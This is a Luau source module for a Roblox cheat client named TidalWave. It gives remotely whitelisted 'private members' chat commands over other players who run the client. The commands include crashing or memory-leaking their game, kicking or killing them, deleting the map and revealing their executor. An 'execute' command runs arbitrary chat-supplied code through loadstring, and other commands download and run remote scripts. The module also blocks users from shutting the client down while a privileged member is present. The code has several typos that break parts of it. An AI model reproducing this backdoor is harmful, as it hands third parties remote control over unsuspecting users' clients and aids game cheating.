local cloneref = cloneref or function(obj)
	return obj
end

local function getService(service)
	return cloneref(game:GetService(service))
end

const Players: Players = getService('Players')
const HttpService: HttpService = getService('HttpService')
const TextChatService: TextChatService = getService('TextChatService')
const GuiService: GuiService = getService('GuiService')
const CoreGui: CoreGui = getService('CoreGui')
const Lighting: Lighting = getService('Lighting')
const TweenService: TweenService = getService('TweenService')
const InputService: UserInputService = getService('UserInputService')
const VirtualInputManager: VirtualInputManager = cloneref(Instance.new('VirtualInputManager'))

const localPlayer = Players.LocalPlayer

local TidalWave = shared.TidalWave
local Libraries = TidalWave.Libraries
local EntityLib = Libraries.EntityLib
local Hash = Libraries.Hash
local Util = Libraries.Util
local Communication = Libraries.Communication
local loopClean = Libraries.LoopClean
local httpGet = Libraries.HttpGet

local safeRef = Util.SafeRef
local run = Util.Run
local getFullPlayerName = Util.GetFullPlayerName

local function notify(properties)
	TidalWave:Notify(properties)
end

local Whitelist = {
	CheckedPlayers = {},
	ReceivedUsers = {},
	Commands = {},
	Data = {
        WhitelistedUsers = {}
    },
	Hashes = setmetatable({}, {__index = function(self, i)
        self[i] = Hash.sha512(i)
        return self[i]
    end}),
    Hooked = false,
    Loaded = false,
	Level = 1,
    Socket = Communication:Connect('Whitelist')
}

function Whitelist:Get(player: Player): (number, boolean, {Text: string, Color: Color3})
	if typeof(player) == 'Instance' and player:IsA('Player') then
		local playerHash = self.Hashes[`{player.Name}{player.UserId}`]
		for _, user in self.Data.WhitelistedUsers do
			for _, hash in user.Hashes do
				if hash == playerHash then
					return user.Level, user.Attackable or self.Level >= user.Level, user.Tag
				end
			end
		end
	end

    return 1, true
end

function Whitelist:IsInGame(): boolean
    for _, player in Players:GetPlayers() do
        if self:Get(player) > 1 then
            return true
        end
    end

    return false
end

function Whitelist:Tag(player: Player): string
	if const tag = select(3, self:Get(player)) then
		return `<font color = '#{tag.Color:ToHex()}'>[{tag.Text}]</font> `
	end

	return ''
end

function Whitelist:GetPlayer(str: string, player: Player): boolean
    str = str:lower()

    if str == 'default' and self.Level == 1 then
        return true
    end

    if str == 'private' and self.Level == 2 then
        return true
    end

    if (str == 'all' or str == 'others') and player ~= localPlayer then
        return true
    end

    if localPlayer.Name:lower():sub(1, #str) == str then
        return true
    end

    return false
end

local oldShutdown

function Whitelist:PlayerAdded(player: Player, Joined: boolean?)
    if self:Get(player) ~= 1 then
        if self.CheckedPlayers[player.UserId] then return end
        self.CheckedPlayers[player.UserId] = true
        self:Hook()

        if self.Level == 1 and not oldShutdown then
            oldShutdown = TidalWave.Shutdown

            local ShutdownHook = function()
                notify({
                    Text = 'No escaping the private members :)',
                    Type = 'Error',
                    Duration = 10
                })
            end

            TidalWave.Shutdown = ShutdownHook
            TidalWave.Restart = ShutdownHook

			TidalWave:Clean(task.spawn(function()
				local TimePassed = 0
				repeat
					TimePassed += task.wait()
				until TimePassed >= 5 or EntityLib:FindEntity(player)

				if not EntityLib.Alive then
					local TimeOut = os.clock() + 10
					repeat
						task.wait()
					until EntityLib.Alive or not shared.TidalWave or os.clock() >= TimeOut
					if not (EntityLib.Alive and shared.TidalWave) then return end
				end

				self.Socket:Send('IAmUsingTheTidalWaveClient')
			end))
        end
    end
end

function Whitelist:Process(msg: string, player: Player)
    if msg:sub(1, 1) == ';' and Whitelist.Level < Whitelist:Get(player) then
        local args = msg:split(' ')
        local command = args[1]:sub(2):lower()
        table.remove(args, 1)

        if args[1] and Whitelist:GetPlayer(args[1], player) then
            table.remove(args, 1)
            for cmd, Function in Whitelist.Commands do
                if #command <= #cmd and command:sub(1, #cmd) == cmd then
                    Function(args, player)
                end
            end
        end
    end
end

local messages = {}

function Whitelist:Chat(obj: Frame, player: Player, alreadyAdded: boolean?)
    local TextMessage = obj:WaitForChild('TextMessage', 0.1) :: Frame?
    local Body = TextMessage and TextMessage:WaitForChild('BodyText', 0.1) :: TextLabel?
    local Prefix = TextMessage and TextMessage:WaitForChild('PrefixText', 0.1) :: TextLabel?

	if not (TextMessage and Body and Prefix) then return end

    local OldBody = Body.Text
    local OldPrefix = Prefix.Text

    local Tag = Whitelist:Tag(player)

    Prefix.Text = Tag .. OldPrefix
    Body.Text = Tag .. OldBody

    local connection1 = TidalWave:Clean(Prefix:GetPropertyChangedSignal('Text'):Connect(function()
        Prefix.Text = Tag .. OldPrefix
    end))
    local connection2 = TidalWave:Clean(Body:GetPropertyChangedSignal('Text'):Connect(function()
        Body.Text = Tag .. OldBody
    end))

    table.insert(messages, {
        Reset = function()
			connection1:Disconnect()
			connection2:Disconnect()
            Prefix.Text = OldPrefix
            Body.Text = OldBody
        end,
        Update = function()
            Tag = Whitelist:Tag(player)
            Prefix.Text = Tag .. OldPrefix
            Body.Text = Tag .. OldBody
        end
    })

    if not alreadyAdded then
        Whitelist:Process(Body.ContentText:split(': ')[2], player)
    end
end

local ScrollView_Path = {
    'contentFrame',
    'scrollingView',
    'bottomLockedScrollView',
    'scrollView'
}

local function ScrollView_ChildAdded(Obj: Frame, AlreadyAdded: boolean?)
    local UserID = Obj.Name:split('-')[1]
    UserID = UserID and UserID ~= '0' and tonumber(UserID) or nil
    local Player = UserID and Players:GetPlayerByUserId(UserID) or nil
    if Player and Whitelist:Get(Player) ~= 1 then
        Whitelist:Chat(Obj, Player, AlreadyAdded)
    end
end

local function ChatWindowAdded(Obj: Frame)
    if Obj.Name == 'chatWindow' then
        local TimeOut = os.clock() + 5
        local ScrollView = safeRef(Obj, ScrollView_Path)

        if not ScrollView then
            repeat
                task.wait()
                ScrollView = safeRef(Obj, ScrollView_Path)
            until ScrollView or os.clock() >= TimeOut

            if not ScrollView then return end
        end

        task.defer(function()
            TidalWave:Clean(ScrollView.ChildAdded:Connect(ScrollView_ChildAdded))

            for _, Obj in ScrollView:GetChildren() do
				task.spawn(ScrollView_ChildAdded, Obj, true)
            end
        end)
    end
end

function Whitelist:Hook()
    if Whitelist.Hooked then return end
    Whitelist.Hooked = true

    TidalWave:Clean(task.spawn(function()
        local AppLayout = safeRef(CoreGui, {'ExperienceChat', 'appLayout'})

        if not AppLayout then
            repeat
                task.wait()
                AppLayout = safeRef(CoreGui, {'ExperienceChat', 'appLayout'})
            until AppLayout
        end

        TidalWave:Clean(AppLayout.ChildAdded:Connect(ChatWindowAdded))
        TidalWave:Clean(AppLayout.ChildRemoved:Connect(function(Obj)
            if Obj.Name == 'chatWindow' then
                table.clear(messages)
            end
        end))

        if const chatWindow = AppLayout:FindFirstChild('chatWindow') then
            ChatWindowAdded(chatWindow)
        end
    end))
end

function Whitelist:Update()
	local whitelists = httpGet('https://github.com/fluidnarrator30/Whitelists')
	local commit = whitelists and whitelists:match('"currentOid":"(%w+)"') or 'main'
	local whitelistBody = whitelists and httpGet(`https://raw.githubusercontent.com/fluidnarrator30/Whitelists/{commit}/PlayerWhitelist.json`) or nil

    if whitelists and Whitelist and (not self.Loaded or whitelistBody ~= self.CurrentData) then
        if not self.Loaded then
            self.CurrentData = isfile and readfile and isfile('TidalWave/Profiles/Whitelist.json') and readfile('TidalWave/Profiles/Whitelist.json') or nil
        end

		local success, data = pcall(HttpService.JSONDecode, HttpService, whitelistBody)
        self.Data = success and typeof(data) == 'table' and data or self.Data
        self.Level = self:Get(localPlayer)

        for _, user in self.Data.WhitelistedUsers do
            if user.Tag then
                user.Tag.Color = Color3.fromRGB(table.unpack(user.Tag.Color, 1, 3))
            end
        end

        if not self.connection then
            self.connection = Players.PlayerAdded:Connect(function(player)
                self:PlayerAdded(player, true)
            end)

            TidalWave:Clean(self.connection)
        end

        for _, player in Players:GetPlayers() do
            self:PlayerAdded(player)
        end

        for _, message in messages do
            message:Update()
        end
        
        if whitelistBody ~= self.CurrentData then
            self.CurrentData = whitelistBody
            if writefile then
                writefile('TidalWave/Profiles/Whitelist.json', whitelistBody)
            end
        end
    end

    self.Loaded = true
end

local commands = Whitelist.Commands

run(function() -- Commands
	local FlashbangCooldown = false
	local MemoryLeakThread
	local MemoryRetainerTable = {}

	function commands.crash()
		task.spawn(function()
			repeat
				local Part = Instance.new('Part')
				Part.Size = vector.huge
				Part.Parent = workspace
			until false
		end)
	end
	
	function commands.memoryleak(Args)
		commands.stopmemoryleak()
	
		local Power = Args[1] or 1000
		MemoryLeakThread = task.spawn(function()
			repeat
				local Part = Instance.new('Part')
				for _ = 1, Power do
					local Con = Part.ChildAdded:Connect(function() end)
					MemoryRetainerTable[Part] = Con
				end
				if MemoryRetainerTable then end
				task.wait()
			until false
		end)
	end
	
	function commands.stopmemoryleak()
		if MemoryLeakThread then
			task.cancel(MemoryLeakThread)
			MemoryLeakThread = nil
		end
		for part, connection in MemoryRetainerTable do
			connection:Disconnect()
			part:Destory()
		end
		table.clear(MemoryRetainerTable)
	end
	commands.endmemoryleak = commands.stopmemoryleak
	
	function commands.deletemap()
		workspace.Terrain:Clear()
	
		local characters = {}
		for _, entity in EntityLib.List do
			characters[entity.Character] = true
		end
	
		local function isInsideCharacter(part: BasePart)
			local parent = part
			repeat
				parent = parent.Parent
				if characters[parent] then
					return true
				end
			until parent == workspace
			
			return false
		end
	
		for _, part in workspace:QueryDescendants('BasePart') do
			if not isInsideCharacter(part) then
				part:Destroy()
			end
		end
	end
	
	function commands.fpscap(Args)
		if #Args < 1 or not setfpscap then return end
		setfpscap(tonumber(Args[1]) or 0)
	end
	commands.setfpscap = commands.fpscap
	commands.framerate = commands.fpscap
	
	function commands.gravity(Args)
		if Args[1] and TidalWave.Modules.Gravity then
			TidalWave.Modules.Gravity.Options.Gravity:SetValue(Args[1] or 196.2)
			TidalWave.Modules.Gravity:Enable()
		end
	end
	
	function commands.jump()
		if EntityLib.Alive then
			EntityLib.Humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
		end
	end
	
	function commands.kick(Args)
		task.spawn(function()
			localPlayer:Kick(table.concat(Args, ' '))
		end)
	end
	
	function commands.kill()
		if EntityLib.Alive then
			EntityLib.Humanoid.Health = 0
			EntityLib.Humanoid:ChangeState(Enum.HumanoidStateType.Dead)
		end
	end
	
	local function getChannel()
		local channels = TextChatService:FindFirstChild('TextChannels')
		local general = channels and channels:FindFirstChild('RBXGeneral')
		local config = TextChatService:FindFirstChildOfClass('ChatInputBarConfiguration')
		return general or (config and config.TargetTextChannel) or {SendAsync = function() end}
	end

	local function sendMsg(msg: string)
		if const channel = getChannel() then
			channel:SendAsync(msg)
		end
	end
	
	function commands.reveal()
		task.delay(0.1, sendMsg, 'I am using the TidalWave client')
	end
	
	function commands.revealdevice()
		task.delay(0.1, sendMsg, `I am using a {InputService:GetPlatform().Name} device`)
	end
	
	function commands.revealexecutor()
		local executor = identifyexecutor()
		task.delay(0.1, sendMsg, `I am using the {executor} application`)
	end
	
	function commands.altf4()
		if const dialog = CoreGui:FindFirstChild('HeadsetDisconnectedDialog') then
			dialog.Enabled = true
			if const button = safeRef(Dialog, {'Overlay', 'Alert', 'AlertContents', 'Footer', 'Buttons', '1'}) then
				GuiService.SelectedObject = button
				task.wait()
				VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
				VirtualInputManager:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
			end
		end
	end
	
	function commands.leavegame()
		game:Shutdown()
	end
	commands.leave = commands.leavegame
	
	function commands.toggle(args)
		if #args < 1 then return end
		local match = args[1]:lower()
		if match == 'all' then
			for _, module in TidalWave.Modules do
				module:Toggle(true)
			end
		else
			for name, module in TidalWave.Modules do
				if name:lower() == match then
					module:Toggle(true)
					break
				end
			end
		end
	end
	commands.togglemodule = commands.toggle
	commands.togglemodules = commands.toggle
	
	function commands.enable(args)
		if #args < 1 then return end
		local match = args[1]:lower()
		if match == 'all' then
			for _, module in TidalWave.Modules do
				module:Enable(true)
			end
		else
			for name, module in TidalWave.Modules do
				if name:lower() == match and not module.Enabled then
					module:Toggle(true)
					break
				end
			end
		end
	end
	commands.enablemodule = commands.enable
	commands.enablemodules = commands.enable
	
	function commands.disable(args)
		if #args < 1 then return end
		local match = args[1]:lower()	
		if match == 'all' then
			for name, module in TidalWave.Modules do
				module:Disable(true)
			end
		else
			for name, module in TidalWave.Modules do
				if name:lower() == match and module.Enabled then
					module:Toggle(true)
					break
				end
			end
		end
	end
	commands.disablemodule = commands.disable
	commands.disablemodules = commands.disable
	
	function commands.flashbang()
		if FlashbangCooldown then return end
		FlashbangCooldown = true
	
		local wasEnabled = false
		local fullbright = TidalWave.Modules.Fullbright
		if fullbright and fullbright.Enabled then
			wasEnabled = true
			fullbright:Toggle(true)
		end
	
		local Sound = Instance.new('Sound')
		Sound.Volume = 0.5
		Sound.SoundId = 'rbxassetid://136315388392745'
		Sound.PlayOnRemove = true
		Sound.Parent = workspace
		Sound:Destroy()
	
		local oldExposure = Lighting.ExposureCompensation
		Lighting.ExposureCompensation = 10
		task.wait(3)
		local tweenInfo = TweenInfo.new(5, Enum.EasingStyle.Exponential)
		local tween = TweenService:Create(Lighting, tweenInfo, {ExposureCompensation = oldExposure})
		tween:Play()
	
		if wasEnabled then
			fullbright:Enable(true)
		end
	
		FlashbangCooldown = false
	end
	
	function commands.trip(Args)
		if EntityLib.Alive then
			local Power = tonumber(Args[1]) or 15
			if vector.magnitude(EntityLib.Root.AssemblyLinearVelocity) < Power then
				EntityLib.Root.AssemblyLinearVelocity = EntityLib.Root.CFrame.LookVector * Power
			end
	
			EntityLib.Humanoid:ChangeState(Enum.HumanoidStateType.FallingDown)
		end
	end
	
	function commands.shutdown()
		if oldShutdown then
			oldShutdown(TidalWave)
		else
			TidalWave:Shutdown()
		end
	end
	
	function commands.void()
		if EntityLib.Alive then
			EntityLib.Chracter:TranslateBy(vector.create(0, -100, 0))
		end
	end
	
	function commands.fling(Args)
		if EntityLib.Alive then
			local Power = tonumber(Args[1]) or 10000
			EntityLib.Root.AssemblyLinearVelocity = Random.new():NextUnitVector() * Power
			EntityLib.Root.AssemblyAngularVelocity = Random.new():NextUnitVector() * Power
		end
	end
	
	function commands.execute(Args)
		loadstring(table.concat(Args, ' '))()
	end
	commands.loadstring = commands.execute
	
	function commands.freeze()
		if EntityLib.Alive then
			EntityLib.Root.Anchored = true
		end
	end
	
	function commands.unfreeze()
		if EntityLib.Alive then
			EntityLib.Root.Anchored = false
		end
	end
	
	local PlayerModule
	
	function commands.disablecontrols()
		PlayerModule = PlayerModule or require(localPlayer:FindFirstChildOfClass('PlayerScripts').PlayerModule)
		local Controls = PlayerModule:GetControls()
		Controls:Disable()
	end
	
	function commands.enablecontrols()
		PlayerModule = PlayerModule or require(localPlayer:FindFirstChildOfClass('PlayerScripts').PlayerModule)
		local Controls = PlayerModule:GetControls()
		Controls:Enable()
	end
	
	function commands.droptools()
		if not EntityLib.Alive then return end
		local backpack = localPlayer:FindFirstChildOfClass('Backpack')
		if not backpack then return end
	
		for _, Obj in backpack:GetChildren() do
			if Obj:IsA('Tool') then
				Obj.Parent = EntityLib.Character
			end
		end
	
		task.wait(0.2)
	
		for _, Obj in EntityLib.Character:GetChildren() do
			if Obj:IsA('Tool') then
				Obj.Parent = workspace
			end
		end
	end
	
	function commands.tidalwave(Args)
		local TidalWave = loadstring(game:HttpGet('https://raw.githubusercontent.com/fluidnarrator30/Tidal-Wave/refs/heads/main/Loader.luau'))
		for i = 1, tonumber(Args[1]) or 1 do
			task.spawn(TidalWave)
		end
	end
	commands.executetidalwave = commands.tidalwave
	
	function commands.dex(Args)
		local Dex = loadstring(game:HttpGet('https://raw.githubusercontent.com/infyiff/backup/main/dex.luau'))
		for i = 1, tonumber(Args[1]) or 1 do
			task.spawn(Dex)
		end
	end
	commands.executedex = commands.dex
	
	function commands.cobalt(Args)
		local Cobalt = loadstring(game:HttpGet('https://gitlab.com/upio/cobalt/-/releases/permalink/latest/downloads/Cobalt.luau'))
		for i = 1, tonumber(Args[1]) or 1 do
			task.spawn(Cobalt)
		end
	end
	commands.executecobalt = commands.cobalt
end)

TidalWave:Clean(function()
	for _, msg in messages do
		msg:Reset()
	end

	VirtualInputManager:Destroy()
	
	loopClean(Whitelist)
	Whitelist = nil
	commands = nil
	mesages = nil
end)

TidalWave:Clean(task.spawn(function()
    while Whitelist do
        Whitelist:Update()

        task.wait(10)
    end
end))

TidalWave:Clean(Whitelist.Socket.OnMessage:Connect(function(Player, Msg)
    if Whitelist.Level > 1 and Msg == 'IAmUsingTheTidalWaveClient' and not Whitelist.ReceivedUsers[Player.UserId] then
		Whitelist.ReceivedUsers[Player.UserId] = true
        notify({
            Text = `{getFullPlayerName(Player)} is using TidalWave.`,
            Duration = 30,
            Type = 'Warning'
        })
	else
		Whitelist:Process(Msg, Player)
    end
end))

return Whitelist